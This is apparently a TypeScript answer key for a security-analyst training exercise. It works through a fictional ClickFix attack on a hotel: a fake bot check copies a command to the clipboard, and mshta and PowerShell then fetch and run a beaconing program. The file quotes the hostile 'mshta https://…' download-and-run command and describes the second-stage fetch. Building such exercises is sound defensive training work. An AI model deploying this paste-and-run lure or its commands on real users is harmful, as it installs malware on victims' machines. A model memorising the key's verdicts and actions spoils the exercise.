import type { PhishKey } from "../types";

export const key: PhishKey = {
  id: "guest-photos-page",
  verdict: "malicious",
  summary:
    "A ClickFix page behind a guest message on a booking platform, the Storm-1865 pattern against hotels. Someone opened a Tripsela account, booked five nights over New Year with free cancellation on Saturday evening (TS-7305-2281), and on Tuesday wrote to the hotel through Tripsela's own messaging with a link to 'photos'. Tripsela relayed the text to reservas@ as it relays every guest message: the notification is Tripsela's real mail (DKIM d=mail.tripsela.com s=ts2026, SPF for 192.0.2.118, DMARC p=reject, all aligned). The mail is clean; the link in the guest's text is not. " +
    "How the page works: its first screen is a copy of the Velquard bot check, word for word the screen a real Velquard check shows (host name, 'Before the page opens...', 'Checking your browser', one 'I am human' button, a reference ID, 'Performance and security by Velquard'). Real kits copy well-known checks because people have learned to press them. The page itself is only a loader, line for line the loader of a real Velquard check: a settings object and two scripts under /.vq/challenge/v3/ on the page's own host. The button's code sits in widget.js, minified and read through a string table as vendor scripts are, so a text search finds no clipboard call in it. On the click it posts no answer anywhere: it fetches a small JSON reply from the page's own server (/a/7Rk2Pq/check), writes the reply's text to the clipboard and swaps the card for the reply's 'Verification steps' (Windows+R, Ctrl+V, Enter). Neither the page source nor its scripts hold the command, as in real kits: only the sandbox's clipboard and the endpoint show it. The person who follows the steps pastes the command into the Run box and starts it herself; the tail '# Velquard verification ID 482913' is what she sees in the Run box. Thirty seconds after the click the page loads two harmless photos, so the visit ends the way she expected. " +
    "What decides it are the tool rows, not the source. Sandbox: HTTP 200 from nginx, one GET on the click, navigator.clipboard 1, the command on the clipboard at the end, no POST. Endpoint, FH-NB-031: at 08:53:52 explorer.exe wrote RunMRU value b = 'mshta https://pelmora-cdn.com/v/482913 # Velquard verification ID 482913\\1' (MRUList 'ba'; the only earlier entry is her file share on 19 November) and in the same second started mshta.exe with that command line. Proxy: her browser fetched the check reply at 08:53:31; 22 s later a GET of the command's address with mshta's MSIE 7.0 user agent, not her browser. Then mshta started powershell.exe, which fetched qv.zip from the same host (WindowsPowerShell user agent), unpacked qvhost.exe (no Authenticode signature) into AppData\\Roaming\\Qorvelt and started it; qvhost.exe added itself to her Run key and has connected to 203.0.113.32:443 about every two minutes since 08:54:03 (26 connections by 09:44). Both hosts were registered on 3 and 4 December. Defender raised a Medium alert two minutes later (Suspicious process executed PowerShell command, powershell.exe started by mshta.exe); it was still New and unassigned when she reported. The same alert title also fires on IT's own scripts, so the parent process is what to read. " +
    "How it differs from a real Velquard check, tool by tool: there the form posts to /.vq/challenge/v3/verify on the same host and the answer is a 302 with a clearance cookie, here the click fetches a text and puts it on the clipboard; there the sandbox counts navigator.clipboard 0, here 1; there the first answer and the scripts come from Velquard's edge (Server: velquard, a 403 with x-vq-mitigated: challenge) and the script calls challenge.velquard.net, here a 200 and both scripts from nginx with no x-vq header and no Velquard host contacted; there the resolver shows the host as a CNAME into Velquard's edge, here a plain A record on a small hosting network; there RunMRU last changed weeks earlier and explorer.exe started only Chrome, Teams and Excel, here a new RunMRU value and mshta.exe started by explorer.exe, then a fetch by mshta and a second stage. " +
    "Scope: d.camacho ran the command, so FH-NB-031 and her account are in scope (a program that connects out on a schedule has been running in her session for an hour). l.freitas opened the same link at 08:47 and stopped at the check: no RunMRU change, no mshta, PowerShell or shell, no connection to either host. " +
    "Response: isolate FH-NB-031 now, preserve and rebuild it, reset her password and sessions (an unknown program ran in her session for an hour, so anything she typed may be known; changing the passwords her browser saved is a defensible extra step: no row shows the browser's files read, but Defender does not log every file read), block both hosts and the beacon address, block the qvhost.exe and qv.zip hashes, hunt every device for the pasted command (RunMRU values that start mshta or PowerShell, programs started by explorer.exe after a visit to the page, connections to both hosts), search for other openers, tell Tripsela about the guest account, find out why two alerts sat unassigned for an hour, and tell her what happened. Do not block Tripsela's mail or Velquard: both are real and did nothing wrong.",
  indicators: [
    {
      spots: ["e20", "e21", "e22", "e5"], type: "paste_and_run", weight: "required", decides: true,
      explain:
        "The page put a command on her clipboard and told her to press Windows+R, Ctrl+V and Enter, and she did: the Run box records every command it starts in the RunMRU key, and explorer.exe (the Run box lives in Explorer) wrote a new value b at 08:53:52 holding 'mshta https://pelmora-cdn.com/v/482913 # Velquard verification ID 482913' followed by \\1. In the same second explorer.exe started mshta.exe with exactly that command line, the proxy shows mshta fetching the address with its own user agent a second later. A bot check never asks for this; a genuine Velquard check sends its answer back to the site and leaves RunMRU and explorer.exe alone.",
      proof:
        "Endpoint, FH-NB-031: 08:53:52 RegistryValueSet by explorer.exe, RunMRU value b = 'mshta https://pelmora-cdn.com/v/482913 # Velquard verification ID 482913\\1', MRUList = 'ba'; 08:53:52 ProcessCreated mshta.exe, parent explorer.exe, the same command line. Proxy: 08:53:31 GET of /a/7Rk2Pq/check by her browser (the click), 08:53:53 GET https://pelmora-cdn.com/v/482913, 3064 bytes, user agent MSIE 7.0 compatible (mshta). Sandbox: one GET on the click, navigator.clipboard 1, the same text on the clipboard at the end of the session (neither the page source nor widget.js shows the clipboard call in plain text).",
    },
    {
      spots: ["w1", "w2", "s1", "e3", "e4", "e45", "e46", "e39", "e5", "e6", "e7", "e8", "e9"], type: "new_domain", weight: "required", decides: true,
      explain:
        "The page host and the host the command fetched from are four and five days old: albumviewer-hub.com was registered on 4 December with a Let's Encrypt certificate the same afternoon, pelmora-cdn.com on 3 December, both behind privacy redaction, both on small hosting networks, both first seen this week. A photo host that a guest picks for holiday photos is not usually a few days old, and a host that serves a file to mshta even less. A real check sits on the site's own, older host, behind a provider registered since 2013.",
      proof:
        "WHOIS: albumviewer-hub.com registered 2026-12-04 (NameCheap, Inc., REDACTED FOR PRIVACY), certificate Let's Encrypt YR2 notBefore 2026-12-04, CT first seen 2026-12-04; pelmora-cdn.com registered 2026-12-03 (Hostinger Operations, UAB), certificate Let's Encrypt YR1 notBefore 2026-12-03, CT first seen 2026-12-03. Proxy: both hosts in the category Newly Registered Domains.",
    },
    {
      spots: ["e22", "e23", "e24", "e25", "e26", "e27", "e28", "e29", "e30", "e31", "e42", "e6", "e10", "e11", "e12", "e37", "e41"], type: "payload_ran", weight: "required", followUp: true,
      explain:
        "Follow-up: the command ran and installed something that is still running. mshta.exe fetched its script from pelmora-cdn.com and started powershell.exe, which downloaded qv.zip from the same host, unpacked qvhost.exe into her AppData\\Roaming\\Qorvelt folder and started it. qvhost.exe wrote itself into her Run key (it starts again at every sign-in), connected to 203.0.113.32:443 at 08:54:03 and again about every two minutes; the Defender summary counts 26 connections up to 09:44:29, after she reported. Defender alerted but nothing in the rows blocked, quarantined or isolated it, and the timeline to 09:50 shows nothing else from qvhost.exe. A program that connects out on a schedule from a user's session is remote control or a loader; either way the device is in someone else's hands until it is isolated and rebuilt.",
      proof:
        "Endpoint, FH-NB-031: 08:53:53 mshta.exe ConnectionSuccess 203.0.113.31:443; 08:53:55 powershell.exe, parent mshta.exe, Invoke-WebRequest of https://pelmora-cdn.com/d/qv.zip, Expand-Archive, start of qvhost.exe; 08:53:58 FileCreated qv.zip SHA-256 c91a341b...; 08:53:59 FileCreated Qorvelt\\qvhost.exe SHA-256 2a9a3732...; 08:54:00 ProcessCreated qvhost.exe, parent powershell.exe; 08:54:06 RegistryValueSet by qvhost.exe, HKCU ...\\CurrentVersion\\Run, value QorveltHost; ConnectionSuccess 203.0.113.32:443 at 08:54:03, 08:56:04, 08:58:05. Proxy: 08:53:56 GET qv.zip, 3912861 bytes received (the 3,912,604-byte file and its response headers), WindowsPowerShell user agent; CONNECT 203.0.113.32:443 at the same times. Records: alert 'Suspicious process executed PowerShell command' (powershell.exe started by mshta.exe, first activity 08:53:55). Records: DeviceNetworkEvents, qvhost.exe to 203.0.113.32:443, 26 connections, last 09:44:29. URLs tool: qv.zip holds qvhost.exe with the same SHA-256.",
    },
    {
      spots: ["e36"], type: "brand_inconsistency", weight: "bonus",
      explain:
        "The page credits Velquard, but nothing Velquard runs is involved. A host behind Velquard resolves as a CNAME into Velquard's edge, answers an unknown browser with a 403 and x-vq headers and loads the challenge script from challenge.velquard.net. Here the resolver answered albumviewer-hub.com with a plain A record on another network, the page and both scripts under /.vq/challenge/v3/ come from nginx with no x-vq header, and the sandbox contacted no Velquard host. The path copies the provider's; the server behind it is not the provider's. The footer credit is copied with the rest of the card.",
      proof:
        "Records, company DNS resolver: albumviewer-hub.com A 198.51.100.86, no CNAME. URLs tool: GET of the page 200, Server: nginx/1.24.0, no x-vq header; orchestrate.js and widget.js Server: nginx/1.24.0; hosts contacted: albumviewer-hub.com. Domain lookup: 198.51.100.86 in AS64791 (Brisavale Hosting LLC), not Velquard's AS64796.",
    },
    {
      // Wave O (R9 playtest): the guest account the attacker opened on the real platform, its own label.
      // Wave R (R11 playtest, tier2): the Partner Hub now shows the guest account's age, so the record decides between the two labels.
      spots: ["e34", "e33", "e35"], type: "attacker_account", weight: "bonus",
      explain:
        "The link reached the hotel through Tripsela's real guest messaging, from a guest account the attacker set up for the purpose: the booking was made on Saturday 5 December at 21:14, a day after the photo host was registered, by a guest with no earlier stays, five nights over New Year with free cancellation, and the only message on it is the one with the link. The Partner Hub's guest profile settles whose account it is: on Tripsela since 5 December 2026, the day of the booking, one booking and no reviews. A taken-over account would have a history before this week; this one was opened for the job. Tripsela's mail is genuine and passes every check; what is not genuine is who opened the account.",
      proof:
        "Mail search: 08:41:09 messages@tripsela.com, 'New message from H. Varnek about reservation TS-7305-2281', open it: DKIM d=mail.tripsela.com pass, the body quotes the guest's text with the albumviewer-hub.com link; 2026-12-05 21:14:52 'New booking TS-7305-2281'. Records: Tripsela Partner Hub, reservation TS-7305-2281: booked 2026-12-05 21:14, free cancellation, earlier stays 0, 1 message from the guest; guest profile: on Tripsela since 5 December 2026, bookings on Tripsela 1, reviews 0. Domain lookup: albumviewer-hub.com registered 2026-12-04.",
    },
    {
      spots: ["e44"], type: "untrusted_signer", weight: "bonus",
      explain:
        "qvhost.exe carries no code signature at all: sigcheck reports Verified: Unsigned and no publisher, and the static read of the archive finds an empty certificate table. The version information names 'Qorvelt Software', which anyone can type into a file. A program that installs itself in a user's AppData and starts at every sign-in, with no signature, is not software IT deployed.",
      proof: "Records: live response on FH-NB-031, sigcheck on qvhost.exe: Verified Unsigned, Publisher n/a, SHA256 2a9a3732... URLs tool, qv.zip: certificate table (security directory) empty, no Authenticode signature.",
    },
    {
      spots: ["e3", "e40"], type: "user_clicked", weight: "bonus",
      explain: "Her own browser opened the page at 08:53:18 from the link in the reservations mailbox. On its own, opening is not yet harm; what she did next (the Run box) is the finding that matters.",
      proof: "Proxy: 08:53:18 GET https://albumviewer-hub.com/a/7Rk2Pq from FH-NB-031, d.camacho, Edge 159, 6141 bytes.",
    },
  ],
  decoys: [
    { spot: "s3", explain: "'Before the page opens, we check that this visit comes from a person' is word for word the sentence of the real Velquard check. ClickFix kits copy the wording of well-known checks; the sentence proves nothing either way. What the button does decides." },
    { spot: "s4", explain: "'Checking your browser before you continue' is the same status line the real check shows while its script runs. Copied here with the rest of the card; it neither clears nor condemns the page." },
    { spot: "s8", explain: "The Velquard link goes to Velquard's real help page on www.velquard.net, copied with the card; the real check links there too. A link to the provider's own help proves nothing about who serves the page: the resolver record, the response headers and the source do." },
    { spot: "s5", explain: "The 'I am human' button is drawn exactly like the real check's button, in the same place and colour. The screen cannot tell you what a button does, and here the page source cannot either (the button's code is in a minified script); the sandbox run can: here the click fetches a text from the page's own server and puts it on the clipboard, while on a real check it posts the answer back to the site." },
    { spot: "s6", explain: "A reference ID is printed on the real check too, so a site owner can look a request up. This one is part of the copied card and is the same in every visit; a 16-character hex string is what the real one looks like as well." },
    { spot: "e13", explain: "A RunMRU value written by explorer.exe looks like the trace you are hunting, but this one is from 19 November and holds \\\\fh-fs01\\Reservas: she opened the reservations file share from the Run box, an ordinary use of it. It is the baseline the 8 December value b is compared with." },
    { spot: "e1", explain: "l.freitas opened the same link at 08:47:21 (the guest's message sat in the shared reservations mailbox). An open is not a run: her rows stop at the page and its icon, and the Defender queries on FH-NB-027 find no RunMRU change, no mshta, PowerShell or shell and no connection to either host." },
    { spot: "e2", explain: "The page icon that l.freitas's browser fetched with the page. Nothing follows it from her laptop." },
    { spot: "e47", explain: "The page's orchestrate.js, fetched by l.freitas's browser with the page. Loading a check's scripts is what opening the page does; nothing ran on her laptop afterwards." },
    { spot: "e48", explain: "The page's widget.js, fetched by l.freitas's browser with the page. She did not press the button: no request for the check reply follows from her laptop." },
  ],
  clears: [
    {
      spots: ["w4", "e32"], reason: "brand_owned_domain", accept: ["aligned_auth", "real_infrastructure", "usual_pattern"],
      explain:
        "Tripsela is the hotel's real booking platform (tripsela.com belongs to Tripsela Travel AB since 2011; its commission invoice of 4 December is ordinary business mail), and the 08:41 notification is Tripsela's own mail: DKIM d=mail.tripsela.com s=ts2026 verifies against the published key and aligns with From tripsela.com, SPF passes for 192.0.2.118 (mta-out-02.mail.tripsela.com, in the mail.tripsela.com record), DMARC p=reject passes; tripsela.com belongs to Tripsela Travel AB since 2011. Tripsela did nothing wrong: it relayed a guest's text as it relays every guest message. The question is who wrote that text, not who carried it.",
    },
    {
      spots: ["e38", "e17", "e14", "e18", "e1", "e49", "e2", "e47", "e48"], reason: "opened_no_data", accept: ["usual_pattern", "content_clean"],
      explain:
        "l.freitas on FH-NB-027: her browser loaded the page, its two scripts and its icon at 08:47:21 (msedge.exe to 198.51.100.86), then she opened the occupancy spreadsheet at 08:49. The three Defender queries on her laptop return 0 rows: no RunMRU change in 30 days, no mshta.exe, PowerShell, cmd or wscript, no connection to 203.0.113.31 or 203.0.113.32. She stopped at the check, so her laptop and account stay out of scope.",
    },
    {
      spots: ["e15", "e16", "e43"], reason: "usual_pattern",
      explain: "d.camacho's own work: Outlook and Edge started by explorer.exe at 08:31, the way every working day starts, and her reservations workbook in Excel at 09:02. They are the baseline for what explorer.exe starts at 08:53.",
    },
  ],
  actions: {
    required: [
      "hunt_pasted_command",
      { action: "isolate_host", targets: ["FH-NB-031"], wrongTargets: ["FH-NB-027"] },
      { action: "reimage_device", targets: ["FH-NB-031"], wrongTargets: ["FH-NB-027"] },
      { action: "block_url", targets: ["albumviewer-hub.com", "pelmora-cdn.com"], wrongTargets: ["tripsela.com", "mail.tripsela.com", "velquard.net", "www.velquard.net"] },
      { action: "block_ip", targets: ["203.0.113.32"], wrongTargets: ["192.0.2.118", "203.0.113.192"] },
      "block_hash",
      { action: "reset_credentials", targets: ["d.camacho@folhara.com"], wrongTargets: ["l.freitas@folhara.com"] },
      "check_clicks",
      { action: "notify_partner", alt: ["report_brand"] },
      "notify_user",
      { action: "preserve_evidence", targets: ["FH-NB-031"], wrongTargets: ["FH-NB-027"], optional: true },
      { action: "revoke_device_token", targets: ["FH-NB-031"], wrongTargets: ["FH-NB-027"], optional: true },
      { action: "rotate_browser_secrets", optional: true },
      { action: "fix_alert_gap", optional: true },
      { action: "purge_mailboxes", optional: true },
      { action: "warn_recipients", optional: true },
      { action: "confirm_with_user", optional: true },
      { action: "escalate_tier2", optional: true },
    ],
    wrong: ["close_tune_detection", "block_sender", "quarantine_file", "genuine_go_ahead"],
  },
  scope: {
    recipients: ["reservas@folhara.com"],
    accounts: ["d.camacho@folhara.com"],
    hosts: ["FH-NB-031"],
  },
  keyTerms: ["RunMRU", "mshta.exe", "Clipboard calls (navigator.clipboard, execCommand)"],
  skills: [
    "Telling a copied bot check from a real one with the tools, when the screen is identical",
    "Reading a sandbox run for clipboard calls when the page source and its scripts show none in plain text",
    "Proving who serves a host: plain A record versus a CNAME into a protection provider, response headers",
    "Finding a pasted Run-box command on the endpoint: RunMRU values and programs started by explorer.exe",
    "Following a paste-and-run chain: mshta, PowerShell, a second stage and its scheduled connections",
    "A genuine platform message that carries an attacker's text: the carrier is clean, the content is not",
    "Scoping by what each person ran, not by who opened the link",
  ],
  reference:
    "Microsoft Threat Intelligence, 'Phishing campaign impersonates Booking.com, delivers a suite of credential-stealing malware' (13 March 2025): Storm-1865 targets hospitality organisations with messages themed as negative guest reviews, requests from prospective guests, online promotion and account verification; a fake CAPTCHA page tells the recipient to open the Windows Run window and paste and launch a command the page put on the clipboard, which uses mshta.exe to download and run code (XWorm, Lumma, VenomRAT, AsyncRAT, Danabot, NetSupport RAT). " +
    "Microsoft Threat Intelligence, 'Think before you Click(Fix): Analyzing the ClickFix social engineering technique' (21 August 2025): the page script copies the command with navigator.clipboard.writeText; commands typed in the Run dialog leave RunMRU entries, and the hunting query looks for RegistryValueSet on RunMRU by explorer.exe with LOLBins such as powershell and mshta; fake verification strings such as 'I am not a robot - reCAPTCHA Verification ID' are part of the pasted text. " +
    "Proofpoint, 'Security Brief: ClickFix Social Engineering Technique Floods Threat Landscape' (November 2024): ClickFix campaigns lead to AsyncRAT, Danabot, DarkGate, Lumma Stealer and NetSupport, much of the 'verify you are human' activity built on an open-source fake reCAPTCHA kit. " +
    "HHS HC3 Sector Alert 'ClickFix Attacks' (29 October 2024, TLP:CLEAR) describes the technique for the health sector. NCSC New Zealand, 'Compromised Websites Serving ClickFix Pages' (2 September 2026): fake CAPTCHA and Turnstile 'Verify you are human' pages whose JavaScript copies PowerShell, Terminal or shell commands to the visitor's clipboard. " +
    "Organisation, guest, booking platform, protection provider, hosts and hashes are fictional; the copied command is display-only and points to an unregistered name.",
};
